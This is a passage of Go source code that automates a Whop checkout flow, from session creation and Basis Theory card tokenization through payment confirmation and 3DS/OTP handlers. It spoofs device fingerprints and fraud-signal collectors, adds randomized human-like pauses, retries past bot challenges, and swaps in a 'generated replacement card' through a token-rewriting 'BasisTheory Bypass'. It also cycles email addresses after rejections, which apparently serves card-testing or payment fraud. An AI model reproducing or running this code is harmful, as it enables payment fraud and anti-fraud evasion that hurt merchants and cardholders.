				"accept":                    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
				"sec-fetch-dest":            "document",
				"sec-fetch-mode":            "navigate",
				"sec-fetch-site":            "none",
				"upgrade-insecure-requests": "1",
			}, httpTimeoutDefault)
		}
	}
	if err != nil {
		r.debugf("Prime request failed: %s", truncRunes(err.Error(), 120))
		r.lineFail("Prime request failed — " + truncRunes(err.Error(), 120))
		return "failed", "checkout page request failed: " + truncRunes(err.Error(), 200)
	}
	if prime.status != 200 {
		r.lineFail(fmt.Sprintf("Prime returned HTTP %d", prime.status))
		return "failed", fmt.Sprintf("checkout page returned HTTP %d", prime.status)
	}
	r.lineOK("Prime", fmt.Sprintf("HTTP %d · page %d bytes", prime.status, len(prime.text)))
	r.debugf("Prime response: HTTP %d len=%d ct=%q cookies=[%s]", prime.status, len(prime.text), prime.header.Get("content-type"), session.jar.names())
	r.debugf("Cookies: %s", session.jar.describe())

	// Create session.
	csrf := session.jar.get("whop.com", "__Host-whop-core.csrf-token")
	ssk := session.jar.get("whop.com", "_whop_ssk")
	if ssk == "" {
		ssk = session.jar.get("whop.com", "whop-core.ssk")
	}
	if ssk != "" {
		r.logf("SSK reused → %s…", maskSecret(ssk))
	} else {
		ssk = uuid4()
		session.jar.set("_whop_ssk", ssk, ".whop.com", "/")
		r.logf("SSK minted → %s…", maskSecret(ssk))
	}
	r.debugf("SSK=%s csrf=%s", maskSecret(ssk), maskSecret(csrf))
	createHeaders := map[string]string{
		"accept":                 "*/*",
		"content-type":           "application/json",
		"origin":                 "https://whop.com",
		"referer":                "",
		"sec-fetch-dest":         "empty",
		"sec-fetch-mode":         "cors",
		"sec-fetch-site":         "same-origin",
		"Api-Version-Date":       cfg.APIVersion,
		"whop-private-schema":    "true",
		"x-fern-runtime":         "browser",
		"x-fern-language":        "JavaScript",
		"x-fern-runtime-version": id.UserAgent,
	}
	if csrf != "" {
		createHeaders["x-csrf"] = csrf
	}
	if ssk != "" {
		createHeaders["x-ssk"] = ssk
	}
	r.logf("Creating checkout session…")
	r.debugf("POST %s body=%s", apiSessions, jcompact(mount))
	createResp, err := r.postWithChallenge(ctx, session, apiSessions, createHeaders, []byte(jcompact(mount)), submitTimeout)
	if err != nil {
		r.logf("Session create error: %s", truncRunes(err.Error(), 120))
		return "failed", "could not create checkout session (network error) — " + truncRunes(err.Error(), 200)
	}
	r.debugf("Session create response: HTTP %d body=%q", createResp.status, truncRunes(createResp.text, 400))
	// Product-link fallback: resolve a plan id from the primed page HTML.
	if isLinkMount && (createResp.status == 400 || createResp.status == 404) {
		re1 := regexp.MustCompile(`[\\"]plan[\\"]?\s*:\s*[\\"]?(plan_[A-Za-z0-9]{8,})`)
		re2 := regexp.MustCompile(`(plan_[A-Za-z0-9]{8,})`)
		var m []string
		if mm := re1.FindStringSubmatch(prime.text); mm != nil {
			m = mm
		} else if mm := re2.FindStringSubmatch(prime.text); mm != nil {
			m = mm
		}
		if m != nil {
			checkoutID = m[1]
			r.logf("Link mount rejected — resolved plan %s", checkoutID)
			createResp, err = r.postWithChallenge(ctx, session, apiSessions, createHeaders, []byte(jcompact(itemsMount(checkoutID))), submitTimeout)
			if err != nil {
				r.logf("Session create error: %s", truncRunes(err.Error(), 120))
				return "failed", "could not create checkout session (network error) — " + truncRunes(err.Error(), 200)
			}
		}
	}
	if createResp.status != 201 {
		r.logf("Session create failed (HTTP %d)", createResp.status)
		r.debugf("create HTTP %d body=%q", createResp.status, truncRunes(createResp.text, 300))
		return "failed", fmt.Sprintf("could not create checkout session (HTTP %d) — %s", createResp.status, truncRunes(createResp.text, 200))
	}
	sessionData, ok := createResp.jsonMap()
	if !ok {
		r.logf("Session create returned invalid JSON")
		return "failed", "checkout session created but missing id or secret"
	}
	sessionID := strField(sessionData, "id")
	sessionSecret := strField(sessionData, "client_secret")
	if sessionSecret == "" {
		sessionSecret = strField(sessionData, "secret")
	}
	sellerID := strField(asMap(sessionData["seller"]), "id")
	if sessionID == "" || sessionSecret == "" {
		r.logf("Session create returned no id/secret")
		return "failed", "checkout session created but missing id or secret"
	}
	r.debugf("Session → %s…", truncRunes(sessionID, 14))
	r.lineOK("Session", sessionID)
	r.debugf("Session: id=%s secret=%s seller_id=%s", sessionID, maskSecret(sessionSecret), sellerID)

	// ── Geo alignment: BIN country is authoritative; only the session currency
	// is re-quoted toward the card country's home currency when offered. ──
	upperStr := func(v any) string { return strings.ToUpper(strings.TrimSpace(strField(map[string]any{"v": v}, "v"))) }
	sessionCountry := upperStr(sessionData["country"])
	if sessionCountry == "" {
		sessionCountry = currencyCountry[upperStr(sessionData["display_currency"])]
	}
	if sessionCountry == "" {
		sessionCountry = currencyCountry[upperStr(asMap(sessionData["quote"])["currency"])]
	}
	available := map[string]bool{}
	for _, cv := range asSlice(sessionData["available_currencies"]) {
		available[strings.ToLower(pyStr(cv))] = true
	}
	targetCountry := detected
	targetCurrency := ""
	quoteCurrency := strings.ToUpper(strField(sessionData, "display_currency"))
	if quoteCurrency == "" {
		quoteCurrency = strings.ToUpper(strField(asMap(sessionData["quote"]), "currency"))
	}
	if targetCountry != "" {
		targetCurrency = currencyForCountry(targetCountry)
	}
	if targetCurrency != "" && len(available) > 0 && !available[strings.ToLower(targetCurrency)] {
		r.lineWarn(fmt.Sprintf("Session does not offer %s for card country %s (available: %s)", targetCurrency, targetCountry, strings.Join(sortedKeys(available), ", ")))
		targetCurrency = ""
	}
	if targetCurrency != "" && strings.ToUpper(targetCurrency) != quoteCurrency {
		curLabel := quoteCurrency
		if curLabel == "" {
			curLabel = "?"
		}
		scLabel := sessionCountry
		if scLabel == "" {
			scLabel = "?"
		}
		r.logf("Re-quote → %s (card country %s)", targetCurrency, targetCountry)
		r.debugf("Re-quote session: country %s → %s, currency %s → %s", scLabel, targetCountry, curLabel, targetCurrency)
		rq, rerr := session.patchRaw(ctx, orderedQuery(apiSessions+"/"+sessionID, "client_secret", sessionSecret),
			createHeaders, []byte(jcompact(map[string]any{"display_currency": strings.ToLower(targetCurrency)})), httpTimeoutDefault)
		if rerr != nil {
			r.logf("Re-quote error (%s) — keeping session currency", truncRunes(rerr.Error(), 80))
		} else if rq.status == 200 {
			if newData, ok := rq.jsonMap(); ok {
				applied := strings.ToLower(strField(newData, "display_currency"))
				if applied == strings.ToLower(targetCurrency) {
					sessionData = newData
					r.lineOK("Currency", targetCurrency+" (card home currency)")
					sessionCountry = targetCountry
				} else {
					app := applied
					if app == "" {
						app = "unchanged"
					}
					r.logf("Re-quote ignored (%s) — keeping session currency", app)
				}
			} else {
				r.logf("Re-quote ignored (invalid JSON) — keeping session currency")
			}
		} else {
			r.logf("Re-quote HTTP %d — keeping session currency", rq.status)
		}
	}
	if targetCurrency != "" && quoteCurrency != "" && strings.ToUpper(targetCurrency) != quoteCurrency {
		// Warn only when the re-quote did not land on the target currency.
		if strings.ToUpper(strField(sessionData, "display_currency")) != strings.ToUpper(targetCurrency) {
			r.lineWarn(fmt.Sprintf("Session currency %s differs from card country currency %s — keeping BIN-country billing %s", quoteCurrency, targetCurrency, billingCountry))
		}
	}
	// BIN country stays authoritative for the billing address/locale. The
	// session's own country is only reported; the Python reference realigns
	// billing here, this port deliberately does not.
	if sessionCountry != "" && sessionCountry != billingCountry {
		r.lineWarn(fmt.Sprintf("Session country %s differs from card BIN country %s — keeping BIN-country billing profile", sessionCountry, billingCountry))
		r.debugf("Geo: session=%s vs billing=%s — keeping billing=%s", sessionCountry, billingCountry, billingCountry)
	} else if sessionCountry != "" {
		r.debugf("Geo OK: session=%s", sessionCountry)
	}
	r.debugf("Session raw: country=%s display_currency=%s quote_currency=%s available=%v", sessionCountry, strField(sessionData, "display_currency"), strField(asMap(sessionData["quote"]), "currency"), sortedKeys(available))

	// Amount from the session quote.
	amtLabel := ""
	amtVal := 0.0
	amtCur := ""
	breakdown := asMap(asMap(sessionData["quote"])["breakdown"])
	total := asMap(breakdown["total"])
	rawTotal := total["amount"]
	currency := strings.ToUpper(strField(total, "currency"))
	if f, ok := asNumber(rawTotal); ok && rawTotal != nil {
		amtVal = f
	}
	if amtVal != 0 {
		amtCur = currency
		sym := ""
		if currency == "USD" {
			sym = "$"
		}
		amtLabel = sym + fmt.Sprintf("%.2f", amtVal)
		if currency != "" && currency != "USD" {
			amtLabel += " " + currency
		}
		r.amountStr = amtLabel
		r.amountVal = amtVal
		r.amountCur = amtCur
		r.logf("Amount → %s", amtLabel)
		r.debugf("Quote total: raw=%s currency=%s", pyStr(rawTotal), currency)
	} else {
		r.lineWarn("Session quote has no total amount")
	}
	checkoutURL := "https://whop.com/checkout/" + sessionID + "/"
	checkoutAPI := apiSessions + "/" + sessionID
	// Python reads anonymous_id/whop_sig_id here but never uses either: the
	// collectors seed cookies directly and the ctok body has no anonymous-id
	// field. Kept as a no-op parity note instead of dead jar lookups.
	xsrfToken := csrf

	// ── 07 · Risk signals ──
	r.section(7, "RISK SIGNALS")
	// ── Fraud-signal collectors first ──
	r.fireFraudCollectors(ctx, session, ssk, checkoutURL, id, acceptLanguage, timezone, defaults.tzEastMin, language)

	// ── 08 · Card tokenization ──
	r.section(8, "CARD TOKENIZATION")
	// ── Basis Theory tokenization (5 calls) ──
	btTraceID := uuid4()
	btIdemKey := uuid4()
	_ = buildBTDevicePayload(id, timezone, languages) // same object as btDeviceCompact
	btDeviceCompact := btDevicePayloadJSON(id, timezone, languages)
	btHeaders := map[string]string{
		"accept":                   "*/*",
		"accept-language":          acceptLanguage,
		"BT-API-KEY":               cfg.BTKey,
		"BT-TRACE-ID":              btTraceID,
		"BT-IDEMPOTENCY-KEY":       btIdemKey,
		"BT-CLIENT-USER-AGENT":     btClientUserAgent,
		"bt-device-info":           base64.StdEncoding.EncodeToString([]byte(btDeviceCompact)),
		"content-type":             "application/json",
		"origin":                   "https://js.basistheory.com",
		"priority":                 "u=1, i",
		"referer":                  "https://js.basistheory.com/web-elements/" + btElementBuild + "/hosted-elements/data-element.html?element_id=" + btElementID,
		"sec-ch-ua":                id.SecChUA,
		"sec-ch-ua-mobile":         id.SecChUAMobile,
		"sec-ch-ua-platform":       id.SecChUAPlatform,
		"sec-fetch-dest":           "empty",
		"sec-fetch-mode":           "cors",
		"sec-fetch-site":           "same-origin",
		"sec-fetch-storage-access": "active",
		"user-agent":               id.UserAgent,
	}
	btHeaders["sec-ch-dpr"] = pyFloatG(id.DevicePixelRatio)
	if id.SecChUAFullVersionList != "" {
		btHeaders["sec-ch-ua-full-version-list"] = id.SecChUAFullVersionList
	}
	r.logf("Tokenizing card via Basis Theory…")
	btToken := ""
	btNonce := ""
	btSessKey := ""
	btFail := ""
	// 1. BT session → nonce + session key
	sessBody := []byte(`{"deviceInfo":` + btDeviceCompact + `}`)
	r.debugf("BT POST %s/sessions (deviceInfo %d bytes, UA=%q)", btBase, len(btDeviceCompact), id.UserAgent)
	sessResp, serr := session.postRaw(ctx, btBase+"/sessions", mergeHeaders(btHeaders, map[string]string{"BT-IDEMPOTENCY-KEY": uuid4()}), sessBody, httpTimeoutDefault)
	if serr != nil {
		btFail = "BT session error: " + truncRunes(serr.Error(), 160)
		r.debugf("BT session error: %s", truncRunes(serr.Error(), 160))
	} else if sessResp.status >= 300 {
		btFail = fmt.Sprintf("BT session HTTP %d: %s", sessResp.status, truncRunes(sessResp.text, 160))
	} else {
		sd, _ := sessResp.jsonMap()
		btNonce = strField(sd, "nonce")
		btSessKey = strField(sd, "session_key")
		if btSessKey == "" {
			btSessKey = strField(sd, "sessionKey")
		}
		r.debugf("BT session: HTTP %d nonce=%s session_key=%s", sessResp.status, maskSecret(btNonce), maskSecret(btSessKey))
		if btNonce == "" || btSessKey == "" {
			btFail = fmt.Sprintf("BT session HTTP %d: %s", sessResp.status, truncRunes(sessResp.text, 160))
		}
	}
	// 2. Token into the container Whop will authorise
	if btFail == "" {
		container := "/card-assembly/" + sha256Hex(btNonce) + "/"
		expiresAt := time.Now().UTC().Add(2 * time.Hour).Format("2006-01-02T15:04:05.000Z")
		var tokBody []byte
		if cfg.BTBypass.Enabled {
			// The extension trigger requires data.number AND data.expiration_year
			// on this POST; include month/year when bypass is on so the rewrite
			// fires. Without bypass the body stays exactly as the reference.
			tokBody = []byte(`{` +
				`"type":"card",` +
				`"data":{"number":` + jcompact(cardNumber) +
				`,"expiration_month":` + jcompact(cardMonth) +
				`,"expiration_year":` + jcompact(cardYear) + `},` +
				`"containers":[` + jcompact(container) + `],` +
				`"expires_at":` + jcompact(expiresAt) + `}`)
		} else {
			tokBody = []byte(`{` +
				`"type":"card",` +
				`"data":{"number":` + jcompact(cardNumber) + `},` +
				`"containers":[` + jcompact(container) + `],` +
				`"expires_at":` + jcompact(expiresAt) + `}`)
		}
		tokBody, tokApply := r.btRewriteBody(tokBody, cfg.BTBypass)
		if tokApply.Applied {
			msg := "BasisTheory Bypass: BT POST /tokens → " + tokApply.Masked
			r.debugf("%s", msg)
			r.lineInfo(msg)
		}
		r.debugf("BT POST %s/tokens container=%s pan=%s (PAN never printed)", btBase, container, maskCard(cardNumber))
		tokResp, terr := session.postRaw(ctx, btBase+"/tokens", mergeHeaders(btHeaders, map[string]string{"BT-IDEMPOTENCY-KEY": uuid4()}), tokBody, httpTimeoutDefault)
		if terr != nil {
			btFail = "BT token error: " + truncRunes(terr.Error(), 160)
		} else if tokResp.status >= 300 {
			btFail = fmt.Sprintf("BT token HTTP %d: %s", tokResp.status, truncRunes(tokResp.text, 160))
		} else {
			td, _ := tokResp.jsonMap()
			btToken = strField(td, "id")
			r.debugf("BT token: HTTP %d id=%s", tokResp.status, btToken)
			if btToken == "" {
				btFail = fmt.Sprintf("BT token HTTP %d: %s", tokResp.status, truncRunes(tokResp.text, 160))
			}
		}
	}
	// 3. Whop authorises the container, then 4./5. the field PATCHes
	if btFail == "" {
		cs, cerr := session.postRaw(ctx, apiBase+"/payment_method_types/card/session", createHeaders,
			[]byte(jcompact(map[string]any{"account_id": sellerID, "nonce": btNonce})), httpTimeoutDefault)
		if cerr != nil {
			r.logf("Card session error: %s", truncRunes(cerr.Error(), 80))
		} else {
			r.debugf("Card session (Whop authorise container): HTTP %d", cs.status)
			if cs.status >= 300 {
				r.logf("Card session HTTP %d (non-fatal)", cs.status)
			}
		}
		patchBase := mergeHeaders(btHeaders, map[string]string{
			"BT-API-KEY":         btSessKey,
			"content-type":       "application/merge-patch+json",
			"BT-IDEMPOTENCY-KEY": uuid4(),
		})
		patches := []struct {
			field    string
			body     string
			referrer string
		}{
			{"expiry", fmt.Sprintf(`{"data":{"expiration_month":%d,"expiration_year":%d}}`, cardMonth, cardYear), "card-expiration-date-element.html"},
			{"cvc", `{"data":{"cvc":` + jcompact(cardCVC) + `}}`, "card-verification-code-element.html"},
		}
		// When the Basis Theory bypass is on, the expiry PATCH also carries the
		// card number so the extension trigger (number + year) fires and the
		// generated replacement card is written to the token. The CVC PATCH
		// keeps its CVC-only shape (the cvc trigger).
		if cfg.BTBypass.Enabled {
			patches[0].body = fmt.Sprintf(`{"data":{"number":%s,"expiration_month":%d,"expiration_year":%d}}`, jcompact(cardNumber), cardMonth, cardYear)
		}
		for _, p := range patches {
			ph := mergeHeaders(patchBase, map[string]string{
				"referer": "https://js.basistheory.com/web-elements/" + btElementBuild + "/hosted-elements/" + p.referrer + "?element_id=" + btElementID,
			})
			r.debugf("BT PATCH %s/tokens/%s field=%s", btBase, btToken, p.field)
			pBody, pApply := r.btRewriteBody([]byte(p.body), cfg.BTBypass)
			if pApply.Applied {
				var msg string
				if pApply.BinSet {
					msg = fmt.Sprintf("BasisTheory Bypass: BT PATCH %s → %s", p.field, pApply.Masked)
				} else {
					msg = fmt.Sprintf("BasisTheory Bypass: BT PATCH %s → CVC kept (%s)", p.field, btCvcMarker(pApply.Mode))
				}
				r.debugf("%s", msg)
				r.lineInfo(msg)
			}
			pr, perr := session.patchRaw(ctx, btBase+"/tokens/"+btToken, ph, pBody, httpTimeoutDefault)
			if perr != nil {
				r.logf("BT %s error: %s", p.field, truncRunes(perr.Error(), 60))
			} else {
				r.debugf("BT %s → HTTP %d", p.field, pr.status)
			}
			if perr == nil && pr.status >= 300 {
				r.logf("BT %s HTTP %d %s", p.field, pr.status, truncRunes(strings.TrimSpace(pr.text), 160))
				if pr.status == 409 {
					// NOTE: additive beyond the Python reference (which only logs the
					// failing PATCH status). Observed live: expiry PATCH is accepted, cvc PATCH conflicts
					// until the element marks the token complete. Retry once the same
					// way the hosted element does (fresh idempotency key + completion
					// flag); still non-fatal like the reference.
					ph2 := mergeHeaders(ph, map[string]string{
						"BT-IDEMPOTENCY-KEY": uuid4(),
						"BT-CARD-COMPLETION": "true",
					})
					r.debugf("BT %s conflict → retry once with BT-CARD-COMPLETION", p.field)
					pr2, perr2 := session.patchRaw(ctx, btBase+"/tokens/"+btToken, ph2, pBody, httpTimeoutDefault)
					if perr2 != nil {
						r.logf("BT %s retry error: %s", p.field, truncRunes(perr2.Error(), 60))
					} else {
						r.logf("BT %s retry → HTTP %d %s", p.field, pr2.status, truncRunes(strings.TrimSpace(pr2.text), 120))
					}
				}
			}
		}
	}
	if btToken == "" {
		r.logf("Basis Theory tokenize failed")
		if btFail == "" {
			btFail = "{}"
		}
		return "failed", "Basis Theory returned no token: " + btFail
	}
	r.lineOK("Card token", btToken)

	// ── Whop API base headers ──
	whopHeadersBase := map[string]string{
		"accept":                 "*/*",
		"origin":                 "https://whop.com",
		"priority":               "u=1, i",
		"referer":                "",
		"sec-fetch-dest":         "empty",
		"sec-fetch-mode":         "cors",
		"sec-fetch-site":         "same-origin",
		"whop-private-schema":    "true",
		"x-fern-runtime":         "browser",
		"x-fern-language":        "JavaScript",
		"x-fern-runtime-version": id.UserAgent,
		"Api-Version-Date":       cfg.APIVersion,
	}
	if ssk != "" {
		whopHeadersBase["x-ssk"] = ssk
	}
	apiGet := func() (*httpResp, error) {
		h := mergeHeaders(whopHeadersBase, buildTelemetryHeaders(cfg.WhopBuild))
		return session.get(ctx, orderedQuery(checkoutAPI, "client_secret", sessionSecret), h, httpTimeoutDefault)
	}

	// ── 09 · Form fill ──
	r.section(9, "FORM FILL")
	// ── Form-fill window with continuous 500ms polling ──
	fillMin, fillMax := cfg.FillMin, cfg.FillMax
	if fillMin < 0 {
		fillMin = 0
	}
	if fillMax < fillMin {
		fillMax = fillMin
	}
	fillDuration := randFloat(fillMin, fillMax)
	r.logf("Form fill (%.0fs) with polling...", fillDuration)
	r.debugf("Form fill window: %.2fs (min %.2f max %.2f), polling every 500ms", fillDuration, cfg.FillMin, cfg.FillMax)
	r.skippedWSSBiometrics()
	fillDeadline := time.Now().Add(time.Duration(fillDuration * float64(time.Second)))
	nextPoll := time.Now().Add(500 * time.Millisecond)
	fillPolls := 0
	for time.Now().Before(fillDeadline) {
		if d := time.Until(nextPoll); d > 0 {
			time.Sleep(d)
		}
		nextPoll = nextPoll.Add(500 * time.Millisecond)
		_, _ = apiGet() // errors swallowed, like the reference
		fillPolls++
	}
	stateResp, err := apiGet()
	if err != nil {
		r.logf("State read failed: %s", truncRunes(err.Error(), 120))
		return "failed", "state read error: " + truncRunes(err.Error(), 200)
	}
	r.lineStep("State", stateResp.status)
	r.logf("State → HTTP %d", stateResp.status)
	r.debugf("Form fill polled %d times; final state HTTP %d body=%q", fillPolls, stateResp.status, truncRunes(stateResp.text, 300))

	// ── Confirmation token body ──
	address := map[string]any{
		"country":     country,
		"line1":       line1,
		"city":        city,
		"state":       state,
		"postal_code": postal,
	}
	if line2 != "" {
		address["line2"] = line2
	}
	billingDetails := map[string]any{
		"email":   email,
		"name":    name,
		"address": address,
	}
	deviceFP := r.buildDeviceFingerprint(id, timezone, browserTD, languages, language)
	browserInfo := map[string]any{
		"platform":                id.Platform,
		"color_depth":             id.ColorDepth,
		"screen_height":           id.ScreenHeight,
		"screen_width":            id.ScreenWidth,
		"javascript_enabled":      true,
		"language":                language,
		"java_enabled":            false,
		"browser_time_difference": browserTD,
		"page_origin":             "https://whop.com",
		"whop_device_v1":          deviceFP,
	}
	network := map[string]any{
		"version":         1,
		"status":          "complete",
		"srflx_ips":       []any{},
		"srflx_endpoints": []any{},
		"elapsed_ms":      randInt(8000, 14000),
	}
	browserInfo["network_v1"] = network
	signals := 0
	if comp, ok := deviceFP["components"].(map[string]any); ok {
		signals = len(comp)
	}
	r.lineOK("Device fingerprint", fmt.Sprintf("%d signals attached", signals))
	r.logf("Device fingerprint attached (%d signals)", signals)
	r.debugf("whop_device_v1: platform=%s tz=%s offset=%s lang=%s screen=%dx%d", id.Platform, timezone, browserTD, language, id.ScreenWidth, id.ScreenHeight)
	if sessionCountry != "" && country != sessionCountry {
		// BIN country is authoritative: the confirmation token keeps the
		// card-country billing address; the mismatch is reported, not patched.
		r.lineWarn(fmt.Sprintf("Session country %s differs from card BIN country %s — confirmation token keeps %s address", sessionCountry, country, country))
		r.debugf("Geo mismatch at submit (%s vs %s) — keeping BIN country (no patch)", country, sessionCountry)
	}
	ctokBody := buildCtokBody(sellerID, btToken, billingDetails, checkoutURL, browserInfo)
	r.debugf("Confirmation token body: billing=%s ctok keys=%s", jcompact(billingDetails), sortedMapKeys(ctokBody))
	ctokHeaders := mergeHeaders(whopHeadersBase, buildTelemetryHeaders(cfg.WhopBuild), map[string]string{"content-type": "application/json"})
	if xsrfToken != "" {
		ctokHeaders["x-xsrf-token"] = xsrfToken
	}

	pause := randFloat(3, 8)
	r.logf("waiting %.1fs · typing billing address", pause)
	r.debugf("Typing pause %.2fs before attaching card", pause)
	sleepSec(pause)
	r.logf("Attaching card + billing details…")
	// ── 10 · Confirmation token ──
	r.section(10, "CONFIRMATION TOKEN")
	r.ch.primeChallenge(ctx, session, sellerID)
	radarHeaders := r.createRadarSession(ctx, session)
	submitHeaders := mergeHeaders(ctokHeaders, buildTelemetryHeaders(cfg.WhopBuild))

	confirmationToken := ""
	var ctokResp *httpResp
	ctokText := ""
	for att := 1; att <= 3; att++ {
		r.debugf("POST %s attempt %d/3", apiConfirmationTokens, att)
		ctokResp, err = r.postWithChallenge(ctx, session, apiConfirmationTokens,
			mergeHeaders(submitHeaders, radarHeaders, r.ch.passiveHeaders()),
			[]byte(jcompact(ctokBody)), submitTimeout)
		if err != nil {
			r.logf("Confirmation token error: %s", truncRunes(err.Error(), 120))
			ctokResp = &httpResp{status: 0, text: err.Error(), header: http.Header{}}
			ctokText = err.Error()
			break
		}
		ctokText = ctokResp.text
		code := ctokResp.status
		r.debugf("Confirmation token response: HTTP %d body=%q", code, truncRunes(ctokText, 400))
		if code == 201 {
			ctokJSON, ok := ctokResp.jsonMap()
			if !ok {
				ctokJSON = map[string]any{}
			}
			confirmationToken = strField(ctokJSON, "id")
			preview := asMap(ctokJSON["payment_method_preview"])
			pmCard := asMap(preview["card"])
			if last4 := strField(pmCard, "last4"); last4 != "" {
				r.logf("Whop card preview: %s · %s · fp %s…", strField(preview, "display_name"), maskCard("****"+last4), truncRunes(strField(pmCard, "fingerprint"), 12))
				if cfg.BTBypass.Enabled {
					r.lineInfo(fmt.Sprintf("Card preview %s · %s (Whop accepted the tokenised card)", strField(preview, "display_name"), maskCard("****"+last4)))
				}
			} else {
				dn := strField(preview, "display_name")
				if dn == "" {
					dn = "Card"
				}
				r.logf("Whop card preview: %s (no fingerprint)", dn)
			}
			break
		}
		if code == 422 {
			bodyLow := strings.ToLower(ctokText)
			if strings.Contains(bodyLow, "disposable") {
				r.logf("Disposable email rejected at tokenize")
				return "failed", "disposable_email · HTTP 422 · " + truncRunes(ctokText, 200)
			}
			if strings.Contains(ctokText, `"email"`) || strings.Contains(bodyLow, "email") {
				r.logf("Email rejected as invalid — retryable with a fresh email")
				return "failed", "email_rejected · HTTP 422 · " + truncRunes(ctokText, 200)
			}
			break
		}
		transient := code == 429 || (code >= 500 && code < 600)
		if !transient || att == 3 {
			break
		}
		r.logf("Confirmation token HTTP %d (transient) — retry %d/3", code, att+1)
		r.debugf("Confirmation token retry: HTTP %d is transient; sleeping before attempt %d", code, att+1)
		sleepSec(randFloat(1.5, 3.5))
	}
	if confirmationToken == "" {
		code := 0
		if ctokResp != nil {
			code = ctokResp.status
		}
		r.logf("Confirmation token failed (HTTP %d)", code)
		r.lineOutcome("Token", code, "failed", truncRunes(ctokText, 200))
		if challengeRequiredResp(ctokResp) != nil {
			return "failed", fmt.Sprintf("challenge_required · HTTP %d · %s", code, truncRunes(ctokText, 200))
		}
		if ctokResp != nil && ctokResp.status == 0 {
			return "failed", "could not attach payment method (network error) — " + truncRunes(ctokText, 200)
		}
		return "failed", fmt.Sprintf("could not attach payment method (HTTP %d) — %s", code, truncRunes(ctokText, 200))
	}
	r.lineOK("Confirmation token", confirmationToken)

	// ── 11 · Payment confirmation ──
	r.section(11, "PAYMENT CONFIRMATION")
	behaviourElapsed := int(time.Since(flowStarted).Seconds() * 1000)
	if behaviourElapsed < 30000 {
		behaviourElapsed = 30000
	}
	maxHidden := behaviourElapsed / 25
	if maxHidden < 1 {
		maxHidden = 1
	}
	behaviourHidden := randInt(0, maxHidden)
	confirmBody := buildConfirmBody(sessionSecret, confirmationToken, email, ssk, behaviourElapsed, behaviourHidden, cfg.WhopBuild)
	r.logf("Submitting payment (confirm)…")
	r.debugf("Confirm body: client_secret=%s confirmation_token=%s behaviour_elapsed=%dms hidden=%d build=%s", maskSecret(sessionSecret), confirmationToken, behaviourElapsed, behaviourHidden, cfg.WhopBuild)
	submitAttempts := 3
	var confirmResp *httpResp
	for att := 1; att <= submitAttempts; att++ {
		h := mergeHeaders(submitHeaders, buildTelemetryHeaders(cfg.WhopBuild))
		r.debugf("POST %s/confirm attempt %d/%d", checkoutAPI, att, submitAttempts)
		confirmResp, err = r.postWithChallenge(ctx, session,
			orderedQuery(checkoutAPI+"/confirm", "client_secret", sessionSecret),
			h, []byte(jcompact(confirmBody)), submitTimeout)
		if err != nil {
			r.logf("Confirm error: %s", truncRunes(err.Error(), 120))
			confirmResp = &httpResp{status: 0, text: err.Error(), header: http.Header{}}
			break
		}
		code := confirmResp.status
		r.debugf("Confirm response: HTTP %d body=%q", code, truncRunes(confirmResp.text, 400))
		if code >= 200 && code < 300 {
			break
		}
		transient := code == 429 || (code >= 500 && code < 600)
		if !transient {
			break
		}
		if att < submitAttempts {
			r.logf("Confirm HTTP %d (transient) — retry %d/%d", code, att+1, submitAttempts)
			if bb, ok := confirmBody["browser_behavior_v1"].(map[string]any); ok {
				bb["submit_count"] = att + 1
			}
			sleepSec(randFloat(1.5, 3.5))
		}
	}
	submitKind, submitDetail := checkoutOutcome(confirmResp)
	code := confirmResp.status
	bodySnip := ""
	if code < 200 || code >= 300 {
		bodySnip = truncRunes(strings.TrimSpace(confirmResp.text), 400)
		submitDetail = fmt.Sprintf("HTTP %d · %s", code, bodySnip)
	}
	if submitKind == "failed" {
		// Always-on capture of the raw reject body (last_confirm_error etc.)
		// so the exact decline reason is visible in host logs.
		r.logDeclineRaw(fmt.Sprintf("confirm HTTP %d", code), confirmResp.text)
	}
	r.lineOutcome("Submit", code, submitKind, submitDetail)
	r.logf("Submit → %s: %s", submitKind, truncRunes(submitDetail, 220))
	confirmSnap := describeSession(confirmResp)
	r.debugf("Server → %s", formatSession(confirmSnap))
	r.debugf("Submit outcome: kind=%s detail=%s", submitKind, truncRunes(submitDetail, 220))
	if challengeRequiredResp(confirmResp) != nil {
		r.logf("Blocked by bot challenge at confirm — retryable")
		return "failed", fmt.Sprintf("challenge_required · HTTP %d · %s", code, truncRunes(confirmResp.text, 200))
	}
	bodyLow := strings.ToLower(bodySnip)
	if code == 422 && strings.Contains(bodyLow, "disposable") {
		r.logf("Disposable email rejected at submit")
		return "failed", "disposable_email · HTTP 422 · " + truncRunes(bodySnip, 200)
	}
	if code == 422 && (strings.Contains(bodySnip, `"email"`) || strings.Contains(bodyLow, "email address") ||
		strings.Contains(bodyLow, "invalid email") || strings.Contains(bodyLow, "real email")) {
		r.logf("Email rejected as invalid — retryable with a fresh email")
		return "failed", "email_rejected · HTTP 422 · " + truncRunes(bodySnip, 200)
	}

	pause = randFloat(2, 4)
	r.logf("waiting %.1fs · post-submit poll", pause)
	sleepSec(pause)
	poll3, err := apiGet()
	if err != nil {
		r.logf("Post-submit poll error: %s", truncRunes(err.Error(), 120))
		return "unknown", "network error: " + truncRunes(err.Error(), 200)
	}
	confirmKind, confirmDetail := checkoutOutcome(poll3)
	r.lineOutcome("Confirm", poll3.status, confirmKind, confirmDetail)
	r.logf("Confirm → %s: %s", confirmKind, truncRunes(confirmDetail, 120))

	rc := &runCtx{
		r: r, ctx: ctx, session: session, cfg: cfg,
		apiVersion: cfg.APIVersion, build: cfg.WhopBuild,
		checkoutAPI: checkoutAPI, sessionSecret: sessionSecret, ssk: ssk,
		baseHeaders: whopHeadersBase, submitHeaders: submitHeaders,
		id: id, language: language, browserTD: browserTD, apiGet: apiGet,
	}

	// runHandlers runs confirm_price → 3DS → OTP in strict order.
	// Returns (result; terminal result has terminal=true).
	runHandlers := func(resp *httpResp) handlerResult {
		h := rc.handleConfirmPrice(resp)
		if h.handled {
			return h
		}
		h = rc.handleCompletePayment(resp)
		if h.handled || h.terminal {
			return h
		}
		return rc.handle2FA(resp)
	}

	// First confirm poll: action handlers.
	if confirmKind == "action" {
		hr := runHandlers(poll3)
		if hr.terminal {
			r.section(12, "FINAL STATUS")
			rc.yunoDebugSummary()
			return hr.kind, hr.detail
		}
		if hr.handled {
			sleepSec(0.5)
			poll3, err = apiGet()
			if err != nil {
				r.logf("Post-confirm poll error: %s", truncRunes(err.Error(), 120))
				return "unknown", "network error: " + truncRunes(err.Error(), 200)
			}
			confirmKind, confirmDetail = checkoutOutcome(poll3)
